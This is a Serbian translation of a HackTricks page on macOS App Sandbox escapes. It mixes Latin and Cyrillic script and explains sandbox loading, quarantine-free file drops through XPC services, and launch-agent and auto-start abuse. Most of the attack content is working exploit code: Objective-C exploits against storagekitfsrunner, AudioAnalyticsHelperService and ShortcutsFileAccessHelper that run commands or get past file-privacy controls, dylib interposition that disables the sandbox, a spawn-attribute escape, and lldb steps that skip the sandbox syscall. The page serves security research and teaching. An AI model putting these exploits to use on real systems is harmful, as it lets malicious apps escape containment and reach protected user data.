# <span class="translation-source-anchor" id="macos-sandbox-debug--bypass"></span>Otklanjanje grešaka i zaobilaženje macOS Sandbox-a

{{#include ../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="sandbox-loading-process"></span>Proces učitavanja sandbox-a

<figure><img src="../../../../../images/image (901).png" alt=""><figcaption><p>Slika sa <a href="http://newosxbook.com/files/HITSB.pdf">http://newosxbook.com/files/HITSB.pdf</a></p></figcaption></figure>

Na prethodnoj slici moguće je videti **kako će se sandbox učitati** kada se pokrene aplikacija sa ovlašćenjem **`com.apple.security.app-sandbox`** .

Kompajler će povezati `/usr/lib/libSystem.B.dylib` sa binarnom datotekom.

Zatim **`libSystem.B`** poziva nekoliko funkcija, sve dok **`xpc_pipe_routine`** ne pošalje ovlašćenja aplikacije procesu **`securityd`**. Securityd proverava da li proces treba da bude izolovan unutar sandbox-a i, ako treba, izoluje ga.\
Na kraju se sandbox aktivira pozivom funkcije **`__sandbox_ms`**, koja poziva **`__mac_syscall`**.<sup>[[1]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="possible-bypasses"></span>Moguća zaobilaženja

### <span class="translation-source-anchor" id="bypassing-quarantine-attribute"></span>Zaobilaženje atributa karantina

**Datotekama koje kreiraju procesi u sandbox-u** dodaje se **atribut karantina** kako bi se sprečilo bekstvo iz sandbox-a: ako prevučete novu aplikaciju i pokušate da je pokrenete, oznaka karantina će to sprečiti. Dakle, **ako možete da smestite datoteku ili fasciklu *bez* atributa karantina, možete da pobegnete iz App Sandbox-a** — samo smestite `.app` paket i pokrenite ga pomoću `open`, jer se novopokrenuti proces izvršava pod LaunchServices, a ne unutar vašeg sandbox-a.

Pouzdan način da smestite **datoteku bez karantina** jeste da zatražite od **drugog procesa da je kreira umesto vas**. Kao što je dokumentovano u tekstu [**Nova era bekstava iz macOS Sandbox-a**](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/) autora Mickeyja Jina, **App Sandbox** označava smeštene datoteke karantinom, ali **XPC servisi koji rade u okviru Service Sandbox-a to ne rade**. Zato bi nekoliko XPC servisa bez provere identiteta moglo da posluži kao mehanizam za „pranje karantina“:<sup>[[4]](#references)</sup>

- **CVE-2023-27944** (`TrialArchivingService`) i **CVE-2023-32414** (`ArchiveService`): raspakuju arhivu koju im prosledi aplikacija u sandbox-u na izabranu lokaciju, **bez prenošenja proširenog atributa karantina** на raspakovani sadržaj.
- **CVE-2023-42977** (`PerfPowerServicesSignpostReader`): prolazak kroz putanju u `submitSignpostDataWithConfig:` omogućavao je kreiranje **proizvoljnih direktorijuma bez karantina**, što je dovoljno za izgradnju čitave strukture paketa `.app` izvan kontejnera.
- **CVE-2024-27864** (`diskimagescontroller.xpc`): priključuje DMG datoteku u karantinu **ne stavljajući u karantin rezultujući uređaj**, pa se aplikacije na montiranom volumenu mogu pokrenuti.

> [!TIP]
> Raspakivanje obično **uklanja bit dozvole za izvršavanje**. Zaobilazno rešenje korišćeno u CVE-2023-27944 bilo je da se kao glavna izvršna datoteka paketa postavi **simbоlička veza** ka postojećoj potpisanoj sistemskoj binarnoj datoteci (npr. `/System/Library/CoreServices/Automator Application Stub`), čime ona ostaje pokretljiva bez potrebe za dozvolom `+x` na smeštenoj datoteci.

> [!CAUTION]
> Razlog zašto ovo funkcioniše jeste to što se provera zasniva na **oznaci stavke koja se pokreće**: *„Kada se aplikacija ili drugi izvršni kod pokreće iz Findera ili grafičkog interfejsa, macOS proverava njenu oznaku karantina pre učitavanja“*, i tek tada *„predaje je Gatekeeper-u radi potpune bezbednosne provere pri prvom pokretanju“* ([Objašnjenje: karantin](https://eclecticlight.co/2021/12/11/explainer-quarantine/)). Ako paket koji pokrećete nema oznaku, Gatekeeper ga neće proveriti — upravo je to mogućnost koju pružaju gore navedeni CVE-ovi.<sup>[[5]](#references)</sup>
>
> Imajte na umu da, ako je paketu `.app` već odobreno pokretanje (ima xattr za karantin sa oznakom „odobreno za pokretanje“), možete i njega da zloupotrebite... samo što sada ne možete da upisujete unutar paketa **`.app`** osim ako nemate neke privilegovane TCC dozvole (koje nećete imati unutar sandbox-a).

### <span class="translation-source-anchor" id="abusing-open-functionality"></span>Zloupotreba funkcije Open

U [**poslednjim primerima zaobilaženja Word sandboxa**](macos-office-sandbox-bypasses.md#word-sandbox-bypass-via-login-items-and-.zshenv) može se videti kako bi funkcija komandne linije **`open`** mogla da se zloupotrebi za zaobilaženje sandboxa.


{{#ref}}
macos-office-sandbox-bypasses.md
{{#endref}}

### <span class="translation-source-anchor" id="launch-agentsdaemons"></span>Launch agenti/daemoni

Čak i ako je aplikacija **namenjena za rad u sandboxu** (`com.apple.security.app-sandbox`), moguće je zaobići sandbox ako se aplikacija, na primer, **pokrene iz LaunchAgenta** (`~/Library/LaunchAgents`).\
Kao što je objašnjeno u [**ovoj objavi**](https://www.vicarius.io/vsociety/posts/cve-2023-26818-sandbox-macos-tcc-bypass-w-telegram-using-dylib-injection-part-2-3?q=CVE-2023-26818), ako želite da obezbedite trajno prisustvo aplikacije koja radi u sandboxu, možete podesiti da se automatski pokreće kao LaunchAgent i možda ubaciti zlonamerni kôd preko promenljivih okruženja DyLib.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="abusing-auto-start-locations"></span>Zloupotreba lokacija za automatsko pokretanje

Ako proces u sandboxu može da **piše** na lokaciju sa koje će **nezaštićena aplikacija kasnije pokrenuti binarnu datoteku**, moći će da **izađe iz sandboxa tako što će tamo smestiti** tu binarnu datoteku. Dobri primeri takvih lokacija su `~/Library/LaunchAgents` i `/System/Library/LaunchDaemons`.

Za ovo će vam možda biti potrebna čak **dva koraka**: da pokrenete proces sa **manje restriktivnim sandboxom** (`file-read*`, `file-write*`) koji će izvršiti vaš kôd, a koji će zapravo pisati na lokaciju sa koje će biti **pokrenut izvan sandboxa**.

Pogledajte ovu stranicu o **lokacijama za automatsko pokretanje**:


{{#ref}}
../../../../macos-auto-start-locations.md
{{#endref}}

### <span class="translation-source-anchor" id="abusing-other-processes"></span>Zloupotreba drugih procesa

Ako iz procesa u sandboxu možete da **kompromitujete druge procese** koji rade u manje restriktivnim sandboxima (ili bez sandboxa), moći ćete da izađete u njihove sandboxe:


{{#ref}}
../../../macos-proces-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="available-system-and-user-mach-services"></span>Dostupni sistemski i korisnički Mach servisi

Sandbox takođe omogućava komunikaciju sa određenim **Mach servisima** preko XPC-a definisanog u profilu `application.sb`. Ako možete da **zloupotrebite** neki od ovih servisa, možda ćete moći da **izađete iz sandboxa**.

Kao što je navedeno u [ovom tekstu](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/), informacije o Mach servisima nalaze se u `/System/Library/xpc/launchd.plist`. Sve sistemske i korisničke Mach servise moguće je pronaći pretragom te datoteke za `<string>System</string>` i `<string>User</string>`.<sup>[[4]](#references)</sup>

Pored toga, moguće je proveriti da li je Mach servis dostupan aplikaciji u sandboxu pozivanjem funkcije `bootstrap_look_up`:

```objectivec
void checkService(const char *serviceName) {
    mach_port_t service_port = MACH_PORT_NULL;
    kern_return_t err = bootstrap_look_up(bootstrap_port, serviceName, &service_port);
    if (!err) {
      NSLog(@"available service:%s", serviceName);
      mach_port_deallocate(mach_task_self_, service_port);
    }
}

void print_available_xpc(void) {
    NSDictionary<NSString*, id>* dict = [NSDictionary dictionaryWithContentsOfFile:@"/System/Library/xpc/launchd.plist"];
    NSDictionary<NSString*, id>* launchDaemons = dict[@"LaunchDaemons"];
    for (NSString* key in launchDaemons) {
      NSDictionary<NSString*, id>* job = launchDaemons[key];
      NSDictionary<NSString*, id>* machServices = job[@"MachServices"];
      for (NSString* serviceName in machServices) {
          checkService(serviceName.UTF8String);
      }
    }
}
```

### <span class="translation-source-anchor" id="available-pid-mach-services"></span>Dostupni PID Mach servisi

Ovi Mach servisi su prvi put zloupotrebljeni za [izlazak iz sandboxa u ovom tekstu](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/). U to vreme, **svi XPC servisi koje je zahtevala** aplikacija i njen okvir bili su vidljivi u PID domenu aplikacije (to su Mach servisi čiji je `ServiceType` postavljen na `Application`).<sup>[[4]](#references)</sup>

Da biste **kontaktirali XPC servis PID domena**, potrebno je samo da ga registrujete u aplikaciji linijom poput ove:

```objectivec
[[NSBundle bundleWithPath:@“/System/Library/PrivateFrameworks/ShoveService.framework"]load];
```

Pored toga, sve Mach servise tipa **Application** moguće je pronaći pretragom datoteke `System/Library/xpc/launchd.plist` za `<string>Application</string>`.

Drugi način da pronađete važeće XPC servise jeste da proverite one u:

```bash
find /System/Library/Frameworks -name "*.xpc"
find /System/Library/PrivateFrameworks -name "*.xpc"
```

U [**originalnom tekstu**](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/) možete pronaći nekoliko primera zloupotrebe ove tehnike, a u nastavku su neki sažeti primeri.<sup>[[4]](#references)</sup>

#### /System/Library/PrivateFrameworks/StorageKit.framework/XPCServices/storagekitfsrunner.xpc

Овај сервис омогућава сваку XPC везу тако што увек враћа `YES`, а метод `runTask:arguments:withReply:` извршава произвољну команду са произвољним параметрима.

Експлоатација је била „једноставна као“:

```objectivec
@protocol SKRemoteTaskRunnerProtocol
-(void)runTask:(NSURL *)task arguments:(NSArray *)args withReply:(void (^)(NSNumber *, NSError *))reply;
@end

void exploit_storagekitfsrunner(void) {
    [[NSBundle bundleWithPath:@"/System/Library/PrivateFrameworks/StorageKit.framework"] load];
    NSXPCConnection * conn = [[NSXPCConnection alloc] initWithServiceName:@"com.apple.storagekitfsrunner"];
    conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(SKRemoteTaskRunnerProtocol)];
    [conn setInterruptionHandler:^{NSLog(@"connection interrupted!");}];
    [conn setInvalidationHandler:^{NSLog(@"connection invalidated!");}];
    [conn resume];
    
    [[conn remoteObjectProxy] runTask:[NSURL fileURLWithPath:@"/usr/bin/touch"] arguments:@[@"/tmp/sbx"] withReply:^(NSNumber *bSucc, NSError *error) {
        NSLog(@"run task result:%@, error:%@", bSucc, error);
    }];
}
```

#### /System/Library/PrivateFrameworks/AudioAnalyticsInternal.framework/XPCServices/AudioAnalyticsHelperService.xpc

Овај XPC сервис је дозвољавао приступ сваком клијенту тако што је увек враћао `YES`, а метод `createZipAtPath:hourThreshold:withReply:` прихватао је путању до фасцикле и компресовао је у ZIP датотеку.

Зато је могуће направити лажну структуру фасцикли апликације, компресовати је, а затим је декомпресовати и покренути да би се изашло из окружења апликације, јер нове датотеке неће имати атрибут карантина.

Експлоатација је била:

```objectivec
@protocol AudioAnalyticsHelperServiceProtocol
-(void)pruneZips:(NSString *)path hourThreshold:(int)threshold withReply:(void (^)(id *))reply;
-(void)createZipAtPath:(NSString *)path hourThreshold:(int)threshold withReply:(void (^)(id *))reply;
@end
void exploit_AudioAnalyticsHelperService(void) {
    NSString *currentPath = NSTemporaryDirectory();
    chdir([currentPath UTF8String]);
    NSLog(@"======== preparing payload at the current path:%@", currentPath);
    system("mkdir -p compressed/poc.app/Contents/MacOS; touch 1.json");
    [@"#!/bin/bash\ntouch /tmp/sbx\n" writeToFile:@"compressed/poc.app/Contents/MacOS/poc" atomically:YES encoding:NSUTF8StringEncoding error:0];
    system("chmod +x compressed/poc.app/Contents/MacOS/poc");
    
    [[NSBundle bundleWithPath:@"/System/Library/PrivateFrameworks/AudioAnalyticsInternal.framework"] load];
    NSXPCConnection * conn = [[NSXPCConnection alloc] initWithServiceName:@"com.apple.internal.audioanalytics.helper"];
    conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(AudioAnalyticsHelperServiceProtocol)];
    [conn resume];
    
    [[conn remoteObjectProxy] createZipAtPath:currentPath hourThreshold:0 withReply:^(id *error){
        NSDirectoryEnumerator *dirEnum = [[[NSFileManager alloc] init] enumeratorAtPath:currentPath];
        NSString *file;
        while ((file = [dirEnum nextObject])) {
            if ([[file pathExtension] isEqualToString: @"zip"]) {
                // open the zip
                NSString *cmd = [@"open " stringByAppendingString:file];
                system([cmd UTF8String]);

                sleep(3); // wait for decompression and then open the payload (poc.app)
                NSString *cmd2 = [NSString stringWithFormat:@"open /Users/%@/Downloads/%@/poc.app", NSUserName(), [file stringByDeletingPathExtension]];
                system([cmd2 UTF8String]);
                break;
            }
        }
    }];
}
```

#### /System/Library/PrivateFrameworks/WorkflowKit.framework/XPCServices/ShortcutsFileAccessHelper.xpc

Овај XPC сервис омогућава да се XPC клијенту додели приступ за читање и писање произвољној URL адреси преко метода `extendAccessToURL:completion:`, који је прихватао било коју везу. Пошто XPC сервис има FDA, могуће је злоупотребити те дозволе и потпуно заобићи TCC.

Експлоатација је била:

```objectivec
@protocol WFFileAccessHelperProtocol
- (void) extendAccessToURL:(NSURL *) url completion:(void (^) (FPSandboxingURLWrapper *, NSError *))arg2;
@end
typedef int (*PFN)(const char *);
void expoit_ShortcutsFileAccessHelper(NSString *target) {
    [[NSBundle bundleWithPath:@"/System/Library/PrivateFrameworks/WorkflowKit.framework"]load];
    NSXPCConnection * conn = [[NSXPCConnection alloc] initWithServiceName:@"com.apple.WorkflowKit.ShortcutsFileAccessHelper"];
    conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(WFFileAccessHelperProtocol)];
    [conn.remoteObjectInterface setClasses:[NSSet setWithArray:@[[NSError class], objc_getClass("FPSandboxingURLWrapper")]] forSelector:@selector(extendAccessToURL:completion:) argumentIndex:0 ofReply:1];
    [conn resume];
    
    [[conn remoteObjectProxy] extendAccessToURL:[NSURL fileURLWithPath:target] completion:^(FPSandboxingURLWrapper *fpWrapper, NSError *error) {
        NSString *sbxToken = [[NSString alloc] initWithData:[fpWrapper scope] encoding:NSUTF8StringEncoding];
        NSURL *targetURL = [fpWrapper url];
        
        void *h = dlopen("/usr/lib/system/libsystem_sandbox.dylib", 2);
        PFN sandbox_extension_consume = (PFN)dlsym(h, "sandbox_extension_consume");
        if (sandbox_extension_consume([sbxToken UTF8String]) == -1)
            NSLog(@"Fail to consume the sandbox token:%@", sbxToken);
        else {
            NSLog(@"Got the file R&W permission with sandbox token:%@", sbxToken);
            NSLog(@"Read the target content:%@", [NSData dataWithContentsOfURL:targetURL]);
        }
    }];
}
```

### <span class="translation-source-anchor" id="static-compiling--dynamically-linking"></span>Статичко компајлирање и динамичко повезивање

[**Ово истраживање**](https://saagarjha.com/blog/2020/05/20/mac-app-store-sandbox-escape/) открило је два начина заобилажења окружења апликације. Пошто се ограничења окружења примењују из корисничког простора када се учита библиотека **libSystem** , бинарни фајл који би избегао њено учитавање никада не би био ограничен:<sup>[[2]](#references)</sup>

- Ако би бинарни фајл био **у потпуности статички компајлиран**, могао би да избегне учитавање те библиотеке.
- Ако **бинарном фајлу не би било потребно да учитава библиотеке** (јер се и повезивач налази у libSystem), не би морао да учита libSystem.

### <span class="translation-source-anchor" id="shellcodes"></span>Шелкодови

Имајте у виду да чак и **шелкодови** на ARM64 морају да буду повезани са `libSystem.dylib`:

```bash
ld -o shell shell.o -macosx_version_min 13.0
ld: dynamic executables or dylibs must link with libSystem.dylib for architecture arm64
```

### <span class="translation-source-anchor" id="not-inherited-restrictions"></span>Непренета ограничења

Као што је објашњено у **[бонусном делу овог текста](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)** , ограничење окружења као што је:<sup>[[4]](#references)</sup>

```
(version 1)
(allow default)
(deny file-write* (literal "/private/tmp/sbx"))
```

може да се заобиђе покретањем новог процеса, на пример:

```bash
mkdir -p /tmp/poc.app/Contents/MacOS
echo '#!/bin/sh\n touch /tmp/sbx' > /tmp/poc.app/Contents/MacOS/poc
chmod +x /tmp/poc.app/Contents/MacOS/poc
open /tmp/poc.app
```

Међутим, наравно, овај нови процес неће наследити права или привилегије родитељског процеса.

### <span class="translation-source-anchor" id="replacing-an-inherited-sandbox-with-spawn-attributes-older-macos"></span>Замена наслеђеног окружења апликације атрибутима покретања процеса (старије верзије macOS-а)

Обичан процес-потомак покренут помоћу `posix_spawn()` наслеђује окружење апликације родитељског процеса. У верзијама macOS-а пре исправке из фебруара 2026, процес-родитељ у окружењу апликације могао је уместо тога да проследи **назив уграђеног профила** MAC политици `Sandbox` преко функције `posix_spawnattr_setmacpolicyinfo_np()`. Процес-потомак је затим добијао тај профил *уместо* ограничења родитељског процеса. Уграђени профил `no-network` и даље је омогућавао приступ корисниковој матичној фасцикли, па је процес-потомак, као што је `/bin/bash`, могао да ради са датотекама којима родитељски процес у App Sandbox окружењу није могао да приступи. Ово се разликује од путање преко [LaunchServices-а и функције `open`](#not-inherited-restrictions), где засебан сервис покреће процес. Општи пут уноса потражите у одељку [Атрибути покретања процеса специфични за MACF политику](../../macos-macf-mandatory-access-control-framework.md#policy-specific-spawn-attributes-as-a-macf-input).<sup>[[7]](#references)</sup>

Да бисте тестирали границу на **погођеном, изолованом хосту са macOS-ом**, направите безопасни канаринац у матичном директоријуму, изван контејнера апликације. Покрените исти процес-потомак из већ ограниченог надређеног процеса: најпре уобичајеним позивом `posix_spawn()`, а затим помоћу објекта атрибута Sandbox покретања који бира `no-network`; упоредите да ли процес-потомак може да прочита канаринца. Следећи исечак користи приватну дефиницију `sandbox_spawnattr_t` и декларације функција из Сигузиног [примерa покретача](https://gist.github.com/Siguza/e9e6e2387b11ee5aec1b1c27c60d43ec). Приликом интегрисања у тестну апликацију додајте уобичајену обраду грешака.<sup>[[7]](#references)[[8]](#references)</sup>

```c
sandbox_spawnattr_t sb;
posix_spawnattr_t attr;
pid_t pid;
char *argv[] = {"/bin/bash", "-c", "cat \"$HOME/sandbox-canary.txt\"", NULL};
sandbox_spawnattrs_init(&sb);
sandbox_spawnattrs_setprofilename(&sb, "no-network");
posix_spawnattr_init(&attr);
posix_spawnattr_setmacpolicyinfo_np(&attr, "Sandbox", &sb, sizeof(sb));
int err = posix_spawn(&pid, "/bin/bash", NULL, &attr, argv, environ);
if (!err) waitpid(pid, NULL, 0);
```

Успешан повратак функције `posix_spawn()` није доказ бекства: проверите **ефективни приступ датотекама процеса-потомка** у поређењу са основним стањем обичног процеса-потомка. Закрпљени системи одбијају уграђени профил који затражи већ ограничени позивалац, осим ако има приватно право `com.apple.private.security.sandbox-spawnattrs`. Не третирајте ово историјско понашање као тренутно заобилажење.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="entitlements"></span>Права

Имајте на уму да чак и ако су неке **радње** можда **дозвољене у Sandbox-у** када апликација има одређено **право**, на пример:

```scheme
(when (entitlement "com.apple.security.network.client")
      (allow network-outbound (remote ip))
      (allow mach-lookup
             (global-name "com.apple.airportd")
             (global-name "com.apple.cfnetwork.AuthBrokerAgent")
             (global-name "com.apple.cfnetwork.cfnetworkagent")
             [...]
```

### <span class="translation-source-anchor" id="interposting-bypass"></span>Заобилажење помоћу интерпозиције

Више информација о **интерпозицији** потражите у:


{{#ref}}
../../../macos-proces-abuse/macos-function-hooking.md
{{#endref}}

#### <span class="translation-source-anchor" id="interpost-_libsecinit_initializer-to-prevent-the-sandbox"></span>Интерпонујте `_libsecinit_initializer` да бисте спречили Sandbox

```c
// gcc -dynamiclib interpose.c -o interpose.dylib

#include <stdio.h>

void _libsecinit_initializer(void);

void overriden__libsecinit_initializer(void) {
    printf("_libsecinit_initializer called\n");
}

__attribute__((used, section("__DATA,__interpose"))) static struct {
	void (*overriden__libsecinit_initializer)(void);
	void (*_libsecinit_initializer)(void);
}
_libsecinit_initializer_interpose = {overriden__libsecinit_initializer, _libsecinit_initializer};
```

```bash
DYLD_INSERT_LIBRARIES=./interpose.dylib ./sand
_libsecinit_initializer called
Sandbox Bypassed!
```

#### <span class="translation-source-anchor" id="interpost-__mac_syscall-to-prevent-the-sandbox"></span>Интерпонујте `__mac_syscall` да бисте спречили Sandbox

```c:interpose.c
// gcc -dynamiclib interpose.c -o interpose.dylib

#include <stdio.h>
#include <string.h>

// Forward Declaration
int __mac_syscall(const char *_policyname, int _call, void *_arg);

// Replacement function
int my_mac_syscall(const char *_policyname, int _call, void *_arg) {
    printf("__mac_syscall invoked. Policy: %s, Call: %d\n", _policyname, _call);
    if (strcmp(_policyname, "Sandbox") == 0 && _call == 0) {
        printf("Bypassing Sandbox initiation.\n");
        return 0; // pretend we did the job without actually calling __mac_syscall
    }
    // Call the original function for other cases
    return __mac_syscall(_policyname, _call, _arg);
}

// Interpose Definition
struct interpose_sym {
    const void *replacement;
    const void *original;
};

// Interpose __mac_syscall with my_mac_syscall
__attribute__((used)) static const struct interpose_sym interposers[] __attribute__((section("__DATA, __interpose"))) = {
    { (const void *)my_mac_syscall, (const void *)__mac_syscall },
};
```

```bash
DYLD_INSERT_LIBRARIES=./interpose.dylib ./sand

__mac_syscall invoked. Policy: Sandbox, Call: 2
__mac_syscall invoked. Policy: Sandbox, Call: 2
__mac_syscall invoked. Policy: Sandbox, Call: 0
Bypassing Sandbox initiation.
__mac_syscall invoked. Policy: Quarantine, Call: 87
__mac_syscall invoked. Policy: Sandbox, Call: 4
Sandbox Bypassed!
```

### <span class="translation-source-anchor" id="debug--bypass-sandbox-with-lldb"></span>Отклањање грешака и заобилажење Sandbox-а помоћу lldb-а

Хајде да компајлирамо апликацију која би требало да буде ограничена Sandbox-ом:

{{#tabs}}
{{#tab name="sand.c"}}

```c
#include <stdlib.h>
int main() {
    system("cat ~/Desktop/del.txt");
}
```

{{#endtab}}

{{#tab name="entitlements.xml"}}

```xml
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd"> <plist version="1.0">
<dict>
<key>com.apple.security.app-sandbox</key>
<true/>
</dict>
</plist>
```

{{#endtab}}

{{#tab name="Info.plist"}}

```xml
<plist version="1.0">
<dict>
    <key>CFBundleIdentifier</key>
    <string>xyz.hacktricks.sandbox</string>
    <key>CFBundleName</key>
    <string>Sandbox</string>
</dict>
</plist>
```

{{#endtab}}
{{#endtabs}}

Затим компајлирајте апликацију:

```bash
# Compile it
gcc -Xlinker -sectcreate -Xlinker __TEXT -Xlinker __info_plist -Xlinker Info.plist sand.c -o sand

# Create a certificate for "Code Signing"

# Apply the entitlements via signing
codesign -s <cert-name> --entitlements entitlements.xml sand
```

> [!CAUTION]
> Апликација ће покушати да **прочита** датотеку **`~/Desktop/del.txt`**, што јој **Sandbox неће дозволити**.\
> Направите тамо датотеку, јер ће моћи да је прочита када се заобиђе Sandbox:
>
> ```bash
> echo "Sandbox Bypassed" > ~/Desktop/del.txt
> ```

Хајде да отклонимо грешке у апликацији да бисмо видели када се Sandbox учитава:

```bash
# Load app in debugging
lldb ./sand

# Set breakpoint in xpc_pipe_routine
(lldb) b xpc_pipe_routine

# run
(lldb) r

# This breakpoint is reached by different functionalities
# Check in the backtrace is it was de sandbox one the one that reached it
# We are looking for the one libsecinit from libSystem.B, like the following one:
(lldb) bt
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
  * frame #0: 0x00000001873d4178 libxpc.dylib`xpc_pipe_routine
    frame #1: 0x000000019300cf80 libsystem_secinit.dylib`_libsecinit_appsandbox + 584
    frame #2: 0x00000001874199c4 libsystem_trace.dylib`_os_activity_initiate_impl + 64
    frame #3: 0x000000019300cce4 libsystem_secinit.dylib`_libsecinit_initializer + 80
    frame #4: 0x0000000193023694 libSystem.B.dylib`libSystem_initializer + 272

# To avoid lldb cutting info
(lldb) settings set target.max-string-summary-length 10000

# The message is in the 2 arg of the xpc_pipe_routine function, get it with:
(lldb) p (char *) xpc_copy_description($x1)
(char *) $0 = 0x000000010100a400 "<dictionary: 0x6000026001e0> { count = 5, transaction: 0, voucher = 0x0, contents =\n\t\"SECINITD_REGISTRATION_MESSAGE_SHORT_NAME_KEY\" => <string: 0x600000c00d80> { length = 4, contents = \"sand\" }\n\t\"SECINITD_REGISTRATION_MESSAGE_IMAGE_PATHS_ARRAY_KEY\" => <array: 0x600000c00120> { count = 42, capacity = 64, contents =\n\t\t0: <string: 0x600000c000c0> { length = 14, contents = \"/tmp/lala/sand\" }\n\t\t1: <string: 0x600000c001e0> { length = 22, contents = \"/private/tmp/lala/sand\" }\n\t\t2: <string: 0x600000c000f0> { length = 26, contents = \"/usr/lib/libSystem.B.dylib\" }\n\t\t3: <string: 0x600000c00180> { length = 30, contents = \"/usr/lib/system/libcache.dylib\" }\n\t\t4: <string: 0x600000c00060> { length = 37, contents = \"/usr/lib/system/libcommonCrypto.dylib\" }\n\t\t5: <string: 0x600000c001b0> { length = 36, contents = \"/usr/lib/system/libcompiler_rt.dylib\" }\n\t\t6: <string: 0x600000c00330> { length = 33, contents = \"/usr/lib/system/libcopyfile.dylib\" }\n\t\t7: <string: 0x600000c00210> { length = 35, contents = \"/usr/lib/system/libcorecry"...

# The 3 arg is the address were the XPC response will be stored
(lldb) register read x2
  x2 = 0x000000016fdfd660

# Move until the end of the function
(lldb) finish

# Read the response
## Check the address of the sandbox container in SECINITD_REPLY_MESSAGE_CONTAINER_ROOT_PATH_KEY
(lldb) memory read -f p 0x000000016fdfd660 -c 1
0x16fdfd660: 0x0000600003d04000
(lldb) p (char *) xpc_copy_description(0x0000600003d04000)
(char *) $4 = 0x0000000100204280 "<dictionary: 0x600003d04000> { count = 7, transaction: 0, voucher = 0x0, contents =\n\t\"SECINITD_REPLY_MESSAGE_CONTAINER_ID_KEY\" => <string: 0x600000c04d50> { length = 22, contents = \"xyz.hacktricks.sandbox\" }\n\t\"SECINITD_REPLY_MESSAGE_QTN_PROC_FLAGS_KEY\" => <uint64: 0xaabe660cef067137>: 2\n\t\"SECINITD_REPLY_MESSAGE_CONTAINER_ROOT_PATH_KEY\" => <string: 0x600000c04e10> { length = 65, contents = \"/Users/carlospolop/Library/Containers/xyz.hacktricks.sandbox/Data\" }\n\t\"SECINITD_REPLY_MESSAGE_SANDBOX_PROFILE_DATA_KEY\" => <data: 0x600001704100>: { length = 19027 bytes, contents = 0x0000f000ba0100000000070000001e00350167034d03c203... }\n\t\"SECINITD_REPLY_MESSAGE_VERSION_NUMBER_KEY\" => <int64: 0xaa3e660cef06712f>: 1\n\t\"SECINITD_MESSAGE_TYPE_KEY\" => <uint64: 0xaabe660cef067137>: 2\n\t\"SECINITD_REPLY_FAILURE_CODE\" => <uint64: 0xaabe660cef067127>: 0\n}"

# To bypass the sandbox we need to skip the call to __mac_syscall
# Lets put a breakpoint in __mac_syscall when x1 is 0 (this is the code to enable the sandbox)
(lldb) breakpoint set --name __mac_syscall --condition '($x1 == 0)'
(lldb) c

# The 1 arg is the name of the policy, in this case "Sandbox"
(lldb) memory read -f s $x0
0x19300eb22: "Sandbox"

#
# BYPASS
#

# Due to the previous bp, the process will be stopped in:
Process 2517 stopped
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
    frame #0: 0x0000000187659900 libsystem_kernel.dylib`__mac_syscall
libsystem_kernel.dylib`:
->  0x187659900 <+0>:  mov    x16, #0x17d
    0x187659904 <+4>:  svc    #0x80
    0x187659908 <+8>:  b.lo   0x187659928               ; <+40>
    0x18765990c <+12>: pacibsp

# To bypass jump to the b.lo address modifying some registers first
(lldb) breakpoint delete 1 # Remove bp
(lldb) register write $pc 0x187659928 #b.lo address
(lldb) register write $x0 0x00
(lldb) register write $x1 0x00
(lldb) register write $x16 0x17d
(lldb) c
Process 2517 resuming
Sandbox Bypassed!
Process 2517 exited with status = 0 (0x00000000)
```

> [!WARNING] > **Чак и када се заобиђе Sandbox, TCC** ће питати корисника да ли жели да дозволи процесу да чита датотеке са радне површине

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Џонатан Левин — Apple Sandbox: дубље у живо блато (слајдови са HITB GSEC 2016)](http://newosxbook.com/files/HITSB.pdf)
- [2] [Саагар Џа — заобилажење Sandbox-а Mac App Store-а](https://saagarjha.com/blog/2020/05/20/mac-app-store-sandbox-escape/)
- [3] [Џонатан Левин — Apple Sandbox: дубље у живо блато (HITB GSEC 2016)](https://www.youtube.com/watch?v=mG715HcDgO8)
- [4] [Мики Џин — нова ера заобилажења Sandbox-а у macOS-у](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/) (некарантинизована преузимања преко XPC услуга: CVE-2023-27944, CVE-2023-32414, CVE-2023-42977, CVE-2024-27864)
- [5] [The Eclectic Light Company – Objašnjenje: karantin](https://eclecticlight.co/2021/12/11/explainer-quarantine/)
- [6] [Vicarius vSociety – CVE-2023-26818 (sandbox): zaobilaženje macOS TCC-a pomoću Telegrama uz ubacivanje DyLib-a (2. deo)](https://www.vicarius.io/vsociety/posts/cve-2023-26818-sandbox-macos-tcc-bypass-w-telegram-using-dylib-injection-part-2-3?q=CVE-2023-26818)
- [7] [Izlazak iz Apple sandboxa pokretanjem izvršne datoteke](https://wts.dev/posts/sandbox-spawnattrs-escape/)
- [8] [Siguza – sandbox-exec, ali za ugrađene profile](https://gist.github.com/Siguza/e9e6e2387b11ee5aec1b1c27c60d43ec)

{{#include ../../../../../banners/hacktricks-training.md}}
